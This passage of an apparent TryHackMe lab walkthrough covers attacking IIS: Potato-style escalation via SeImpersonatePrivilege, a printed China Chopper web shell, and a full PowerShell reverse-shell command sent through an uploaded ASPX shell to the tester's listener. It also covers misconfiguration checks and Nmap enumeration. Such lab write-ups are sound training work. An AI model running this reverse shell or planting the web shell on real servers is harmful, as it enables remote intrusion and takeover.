The `SeImpersonatePrivilege` entry is the one that matters most for post-exploitation. This privilege allows a process to impersonate any user who connects to it at the Windows token level. It is what makes PrintSpoofer, JuicyPotato, and GodPotato work. Potato-style tools force a SYSTEM-level process to authenticate to an attacker-controlled named pipe, then use `SeImpersonatePrivilege` to steal the SYSTEM token from that authentication, which is why this privilege is the standard escalation path from any network service identity. These tools abuse impersonation to escalate from `iis apppool\defaultapppool` to `SYSTEM`.

Privilege escalation from this point is outside the scope of this room. What is worth understanding is that landing an ASPX shell on a default IIS installation gives you a predictable starting privilege, and that privilege has a well-documented escalation path.

#### China Chopper: What Real-World ASPX Shells Look Like

While the shell you built for this task is functional, real-world threat actors often use much smaller and harder-to-detect shells. China Chopper is the most historically significant example.

China Chopper was first documented in 2012 and has appeared in major incident reports ever since. HAFNIUM used China Chopper variants extensively during the Exchange ProxyLogon campaign in 2021 (MITRE ATT&CK T1505.003). The reason it keeps appearing is its size: the server-side component is 73 bytes.

The entire server-side component is a single line:

```text
<​%@ Page Language="Jscript"%​><​%eval(Request.Item["chopper"],"unsafe");%​>
```

That count includes the trailing newline. The file saved to disk is 73 bytes total. The attacker communicates through a separate client-side tool that sends encoded commands via HTTP POST to the `chopper` parameter. The shell accepts encoded payloads, making it harder to detect through simple request-body inspection. Defenders hunt for China Chopper by looking for ASPX files containing `eval(` or `execute(` patterns, particularly in directories that should not contain user-created files.

There are two things to remember about China Chopper from a defender's standpoint: its 73-byte server-side component and the `eval(` pattern in the file content. Antivirus and EDR signatures often key on that string.

---------------------------------------------------------------------------------------

Start a penelope listener on port 443:

```bash
┌──(kali㉿kali)-[/mnt/…/TryHackMe/Walkthroughs/Medium/Web_Server_Attacks_II]
└─$ penelope -i tun0 -p 443  
[+] Listening for reverse shells on 192.168.129.174:443 
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)

```

Trigger the reverse shell with `curl`

```bash
┌──(kali㉿kali)-[/mnt/…/TryHackMe/Walkthroughs/Medium/Web_Server_Attacks_II]
└─$ curl -G "http://$TARGET_IP/webdav/cmd2.aspx" --data-urlencode 'cmd=powershell -NoP -NonI -W Hidden -Exec Bypass -c "$client = New-Object System.Net.Sockets.TCPClient('"'"'192.168.129.174'"'"',443);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes,0,$bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + '"'"'PS '"'"' + (pwd).Path + '"'"'> '"'"';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"'

```

#### After triggering the ASPX shell, what user account is returned by the whoami command?

Answer Format: lowercase, e.g., nt authority\system

```bash
┌──(kali㉿kali)-[/mnt/…/TryHackMe/Walkthroughs/Medium/Web_Server_Attacks_II]
└─$ penelope -i tun0 -p 443  
[+] Listening for reverse shells on 192.168.129.174:443 
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] [New Reverse Shell] => CHANGE-MY-HOSTN 10.80.152.35 Microsoft_Windows_Server_2019_Datacenter-x64-based_PC 👤 iis apppool\defaultapppool 😍 Session ID <1>
[+] Added readline support...
[+] Interacting with session [1] • Readline • Menu key Ctrl-D ⇐
[+] Session log: /home/kali/.penelope/sessions/CHANGE-MY-HOSTN~10.80.152.35-Microsoft_Windows_Server_2019_Datacenter-x64-based_PC/2026_12_29-14_03_01-608-iis apppool\defaultapppool.log
─────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
PS C:\windows\system32\inetsrv> whoami
iis apppool\defaultapppool
PS C:\windows\system32\inetsrv> 
```

Answer: `iis apppool\defaultapppool`

#### What Windows privilege, visible in whoami /priv output from the reverse shell, enables Potato-style privilege escalation from an IIS shell?

```bash
PS C:\windows\system32\inetsrv> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State   
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeAuditPrivilege              Generate security audits                  Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
PS C:\windows\system32\inetsrv> 
```

Answer: `SeImpersonatePrivilege`

---------------------------------------------------------------------------------------

### Task 6: IIS Misconfiguration

So far, we have exploited a specific feature, WebDAV, that was intentionally configured on the server. The attack chain in Tasks 4 and 5 required write permission, script execution, and WebDAV to be enabled simultaneously. That is one type of IIS attack surface. This task covers a different category: configurations that are wrong by default or easy to accidentally enable, each of which creates a finding on its own without needing a CVE or an exploit chain.

Misconfigurations are the most common IIS attack surface in real-world engagements. A penetration tester who skips this check before reaching for exploit tools will often miss the easiest findings.

#### Misconfiguration 1: Directory Listing Enabled

**What It Is**: When IIS has no default document configured for a directory (no `index.html`, no `default.aspx`), and the `Directory Browsing` feature is enabled in IIS Manager, IIS renders a file listing instead of returning a `403 Forbidden` error. This is commonly called directory listing.

**Why It Matters**: Directory listing directly exposes the contents of web directories. Backup files, configuration exports, uploaded user content, and source code backups become visible and downloadable without any authentication.

To check it, navigate to any directory on the target:

```bash
root@ip-10-82-74-10:~# curl http://10.80.152.35/uploads/
<html><head><title>10.80.152.35 - /uploads/</title></head><body><H1>10.80.152.35 - /uploads/</H1><hr>

<pre><A HREF="/">[To Parent Directory]</A><br><br>
 4/13/2026  2:25 PM           31 <A HREF="/uploads/config.bak">config.bak</A><br>
 4/13/2026  2:25 PM          168 <A HREF="/uploads/web.config">web.config</A><br></pre><hr></body></html>
```

Directory listing is on. Look specifically for extensions that should not be publicly accessible: `.bak`, `.config`, `.log`, `.zip`, `.sql`.

#### Misconfiguration 2: HTTP PUT and DELETE Without Authentication

You already exercised this in Tasks 4 and 5. The `OPTIONS` check from Task 2 revealed it:

```bash
curl -X OPTIONS http://10.80.152.35/ -sv 2>&1 | grep "Allow:"
```

If the `Allow:` header includes `PUT` or `DELETE` without any authentication requirement, unauthenticated file upload is possible. WebDAV does not have to be limited to `/webdav/`. Some administrators enable it globally, which means every directory on the site is potentially writable.

#### Misconfiguration 3: web.config Exposure

`web.config` is the ASP.NET application configuration file. It contains database connection strings, API keys, SMTP credentials, encryption keys, and application settings. IIS normally blocks `.config` files via a request filtering rule or a handler mapping that returns a `404`. If that rule is removed or a MIME mapping is added incorrectly, `web.config` becomes downloadable:

```bash
curl http://10.80.152.35/web.config
```

A `200` response with XML content starting with `<configuration>` is a high-severity finding. The connection strings section alone often contains database credentials.

#### Misconfiguration 4: Verbose Error Messages

IIS in development mode returns full .NET stack traces when an application error occurs. These traces expose internal file paths like `C:\inetpub\wwwroot\App\Controllers\AccountController.cs`, the .NET framework version, the database query that failed, and sometimes the server's internal IP address.

In production, the `customErrors` setting in `web.config` should be set to `On` to replace stack traces with a generic error page:

```xml
<system.web>
  <customErrors mode="On" />
</system.web>
```

When `customErrors` is `Off`, triggering any application error returns a full stack trace to all callers, local and remote. The ASP.NET default is `RemoteOnly`, which protects remote callers but still exposes traces to localhost. A server configured with `customErrors` absent from `web.config` may not be as exposed as it appears on a remote pentest. Only a server where `customErrors` has been explicitly set to `Off` sends stack traces to external clients.

#### Misconfiguration 5: trace.axd Left Enabled

ASP.NET includes a built-in diagnostic handler at `trace.axd`. When enabled, visiting `http://target/trace.axd` returns the application trace log for recent requests. This log can include HTTP headers, form values, session state, cookies, and internal timing data for every recent request to the application. By default, the trace log holds the 50 most recent requests (`requestLimit="50"` in the `<trace>` element). On active servers, that window closes quickly.

To check whether it is accessible:

```bash
curl http://10.80.152.35/trace.axd
```

A `200` response confirming the trace viewer is accessible is a finding. In production, `trace.axd` should be disabled by setting `<trace enabled="false"/>` in `web.config`. Some older IIS deployments leave it on because it was enabled during development and never turned off before going live.

The reason this matters beyond just information disclosure: session cookies and authentication tokens visible in the trace log can be replayed directly.

#### Misconfiguration 6: TRACE Method Enabled

The HTTP `TRACE` method is different from the ASP.NET `trace.axd` handler. HTTP `TRACE` echoes the incoming request back to the caller and was designed for diagnostic loopback testing. In production, it serves no legitimate purpose and can enable Cross-Site Tracing (XST) attacks.

To check whether `TRACE` is enabled:

```bash
curl -X TRACE http://10.80.152.35 -sv
```

A `200` response with the request echoed back in the body confirms `TRACE` is live. The correct state is `405 Method Not Allowed`.

> [!NOTE]  
> Modern browsers block `TRACE` in XMLHttpRequest, which eliminates the XST attack vector in practice for browser-based scenarios. `TRACE` enabled is still worth reporting as a configuration hygiene finding, but severity should reflect that the primary attack path requires an outdated browser or a non-browser HTTP client.

#### Misconfiguration 7: Application Pool Running as a Privileged Account

The default AppPool identity (`ApplicationPoolIdentity`) is low-privilege. But administrators sometimes configure AppPools to run as `SYSTEM`, `Administrator`, or a domain admin account, often to avoid permission errors on file shares or databases. If you have the ASPX shell from Task 5 still in place, check the AppPool identity by running:

```bash
curl "http://10.80.152.35/webdav/cmd.aspx?cmd=whoami"
```

If the output is `nt authority\system` or a domain admin username instead of `iis apppool\defaultapppool`, the misconfiguration gives you immediate elevated access without any additional privilege escalation step.

---------------------------------------------------------------------------------------

#### Navigate to the /uploads/ directory on the target. What sensitive file extension is visible in the directory listing?

Answer Format: include the dot, e.g., .bak

```bash
┌──(kali㉿kali)-[/mnt/…/TryHackMe/Walkthroughs/Medium/Web_Server_Attacks_II]
└─$ curl -s http://$TARGET_IP/uploads/ | html2text
****** 10.80.152.35 - /uploads/ ******
===============================================================================
[To Parent Directory]

 4/13/2026  2:25 PM           31 config.bak
 4/13/2026  2:25 PM          168 web.config
===============================================================================
```

Answer: `.bak`

#### What ASP.NET diagnostic handler URL path should be disabled in production as it can expose session data, cookies, and request history?

Answer: `trace.axd`

---------------------------------------------------------------------------------------

### Task 7: Automation

The previous tasks built up the IIS attack surface manually, one `curl` command at a time. Identifying allowed HTTP methods, confirming WebDAV, and finding authentication requirements: each of those checks took a separate step. Nmap's **NSE (Nmap Scripting Engine)** lets you run all of them in a single scan pass. Understanding which scripts to reach for and what their output means is a core skill for IIS assessments.

#### NSE Scripts for IIS

Nmap ships with a set of HTTP scripts that map directly to the checks you have already done by hand:

|Script|What It Does|
|----|----|
|`http-methods`|Sends an `OPTIONS` request and parses the `Allow:` header to list permitted methods|
|`http-webdav-scan`|Probes for WebDAV support and retrieves the server's DAV headers|
|`http-iis-webdav-vuln`|Tests for IIS WebDAV authentication bypass (CVE-2009-1535, affects IIS 5 and 6)|
|`http-ntlm-info`|Sends an `NTLM` authentication request to a given path and extracts target information from the NTLM challenge response.|

All of these are included in a standard Nmap installation; no additional plugins are required.

#### Service Version Detection

Start with a version scan before running scripts:

```bash
user@tryhackme$ nmap -sV -p 80 10.80.152.35
Starting Nmap 7.80 ( https://nmap.org ) at 2026-05-06 19:32 BST
mass_dns: warning: Unable to open /etc/resolv.conf. Try using --system-dns or specify valid servers with --dns-servers
mass_dns: warning: Unable to determine any DNS servers. Reverse DNS is disabled. Try using --system-dns or specify valid servers with --dns-servers
Nmap scan report for 10.80.152.35 (10.82.179.57)
Host is up (0.00045s latency).

PORT   STATE SERVICE VERSION
80/tcp open  http    Microsoft IIS httpd 10.0
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 7.75 seconds
```

This confirms what the `Server:` header showed in Task 2. With the version in hand, you know the applicable CVE range and which scripts to run next.

#### Enumerating HTTP Methods

The `http-methods` script automates the `OPTIONS` request you ran manually in Task 2. Run it against the root first:

```bash
root@tryhackme:~# nmap --script http-methods -p 80 10.80.152.35
Starting Nmap 7.80 ( https://nmap.org ) at 2026-05-06 19:33 BST
mass_dns: warning: Unable to open /etc/resolv.conf. Try using --system-dns or specify valid servers with --dns-servers
mass_dns: warning: Unable to determine any DNS servers. Reverse DNS is disabled. Try using --system-dns or specify valid servers with --dns-servers
Nmap scan report for 10.80.152.35 (10.82.179.57)
Host is up (0.00037s latency).

PORT   STATE SERVICE
80/tcp open  http
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD POST COPY PROPFIND DELETE MOVE PROPPATCH MKCOL LOCK UNLOCK PUT
|_  Potentially risky methods: TRACE COPY PROPFIND DELETE MOVE PROPPATCH MKCOL LOCK UNLOCK PUT

Nmap done: 1 IP address (1 host up) scanned in 0.57 seconds
```

Notice that the root path already exposes `WebDAV` methods, which means `WebDAV` is enabled globally on the server, not just on `/webdav/`. This is a misconfiguration in itself

#### Detecting WebDAV

The `http-webdav-scan` script probes for WebDAV by sending a `PROPFIND` request and reading the DAV response headers:

```bash
root@tryhackme:~# nmap --script http-webdav-scan -p 80 10.80.152.35
Starting Nmap 7.80 ( https://nmap.org ) at 2026-05-06 19:40 BST
mass_dns: warning: Unable to open /etc/resolv.conf. Try using --system-dns or specify valid servers with --dns-servers
mass_dns: warning: Unable to determine any DNS servers. Reverse DNS is disabled. Try using --system-dns or specify valid servers with --dns-servers
Nmap scan report for 10.80.152.35 (10.82.179.57)
Host is up (0.00037s latency).

PORT   STATE SERVICE
80/tcp open  http
| http-webdav-scan: 
|   Public Options: OPTIONS, TRACE, GET, HEAD, POST, PROPFIND, PROPPATCH, MKCOL, PUT, DELETE, COPY, MOVE, LOCK, UNLOCK
|   Allowed Methods: OPTIONS, TRACE, GET, HEAD, POST, COPY, PROPFIND, DELETE, MOVE, PROPPATCH, MKCOL, LOCK, UNLOCK
|   Server Date: Wed, 06 May 2026 18:40:54 GMT
|   WebDAV type: Unknown
|_  Server Type: Microsoft-IIS/10.0

Nmap done: 1 IP address (1 host up) scanned in 0.53 second
```

Although the scan returns `WebDAV type: Unknown`, WebDAV is clearly confirmed by the presence of WebDAV-specific verbs in the `Public Options` line, `PROPFIND`, `PROPPATCH`, `MKCOL`, `COPY`, `MOVE`, `LOCK`, and `UNLOCK` are not part of standard HTTP and only appear when WebDAV is enabled. The `Allowed Methods` line further confirms that these verbs are accepted by the server. The `WebDAV type: Unknown` result is a Nmap version difference; Nmap 7.80 could not fingerprint the specific WebDAV implementation, but the verb list leaves no ambiguity. Combined with the `Server Type: Microsoft-IIS/10.0` field, we have a complete picture: this is an IIS 10.0 server with WebDAV enabled and accepting write operations

#### Identifying Authentication Requirements

The `http-ntlm-info` script sends a request to the WebDAV path and extracts detailed information from the NTLM challenge response, confirming both the authentication type and the lab machine details:

```bash
root@tryhackme:~# nmap --script http-ntlm-info --script-args http-ntlm-info.root=/webdav/ -p 80 10.80.152.35
Starting Nmap 7.80 ( https://nmap.org ) at 2026-05-06 19:54 BST
mass_dns: warning: Unable to open /etc/resolv.conf. Try using --system-dns or specify valid servers with --dns-servers
mass_dns: warning: Unable to determine any DNS servers. Reverse DNS is disabled. Try using --system-dns or specify valid servers with --dns-servers
Nmap scan report for 10.80.152.35 (10.82.179.57)
Host is up (0.00036s latency).

PORT   STATE SERVICE
80/tcp open  http
| http-ntlm-info: 
|   Target_Name: CHANGE-MY-HOSTN
|   NetBIOS_Domain_Name: CHANGE-MY-HOSTN
|   NetBIOS_Computer_Name: CHANGE-MY-HOSTN
|   DNS_Domain_Name: CHANGE-MY-HOSTNAME
|   DNS_Computer_Name: CHANGE-MY-HOSTNAME
|_  Product_Version: 10.0.17763

Nmap done: 1 IP address (1 host up) scanned in 0.57 seconds
```

The `Product_Version: 10.0.17763` confirms Windows Server 2019, and the machine hostname is visible in the `NetBIOS_Computer_Name` field - all of this from a single unauthenticated probe.

Automation condenses everything you did manually across the previous tasks into a single Nmap scan pass. Rather than running individual curl commands to check headers, probe WebDAV, and identify authentication, NSE scripts surface the same findings in seconds.

---------------------------------------------------------------------------------------

#### What nmap NSE script enumerates allowed HTTP methods on a web server?

Answer: `http-methods`

---------------------------------------------------------------------------------------

### Task 8: Conclusion

You have worked through the IIS attack chain from initial reconnaissance to interactive shell access, and covered a survey of misconfigurations that appear across real-world engagements. The techniques here appear in public incident reports from major threat actor groups and in pentest findings across enterprise environments.

#### Key Takeaways

- IIS fingerprinting establishes the version and feature surface before any active exploitation, because the version determines which CVEs apply and enabled features like WebDAV reveal direct attack paths.
- The 8.3 tilde enumeration technique reveals hidden files and directories that wordlist brute-forcing misses, because the short-name format is predictable even when the full filename is not.
- WebDAV shell upload requires three conditions to be met simultaneously: WebDAV enabled, write permission, and Script Execute permission on the same directory. The PUT-MOVE bypass works because handler mappings apply at request time, not at upload time.
- ASPX web shells run under the Application Pool identity, which by default carries `SeImpersonatePrivilege`, making Potato-style privilege escalation the natural next step after shell acquisition.
- IIS misconfigurations like directory listing, unauthenticated WebDAV, `web.config` exposure, and `trace.axd` being accessible each create exploitable conditions independently, without requiring any CVE.

Stay tuned for more exciting rooms for mastering pentesting skills.

---------------------------------------------------------------------------------------

For additional information, please see the references below.

## References

- [curl - Homepage](https://curl.se/)
- [curl - Linux manual page](https://man7.org/linux/man-pages/man1/curl.1.html)
- [cURL - Wikipedia](https://en.wikipedia.org/wiki/CURL)
- [export - Linux manual page](https://www.man7.org/linux/man-pages/man1/export.1p.html)
- [html2text - Linux manual page](https://linux.die.net/man/1/html2text)
- [HTTP headers - MDN](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers)
- [HTTP request methods - MDN](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Methods)
- [Internet Information Services - Wikipedia](https://en.wikipedia.org/wiki/Internet_Information_Services)
- [Penelope - GitHub](https://github.com/brightio/penelope)
- [Penelope - Kali Tools](https://www.kali.org/tools/penelope/)
- [Web server - Wikipedia](https://en.wikipedia.org/wiki/Web_server)
- [WebDAV - Wikipedia](https://en.wikipedia.org/wiki/WebDAV)
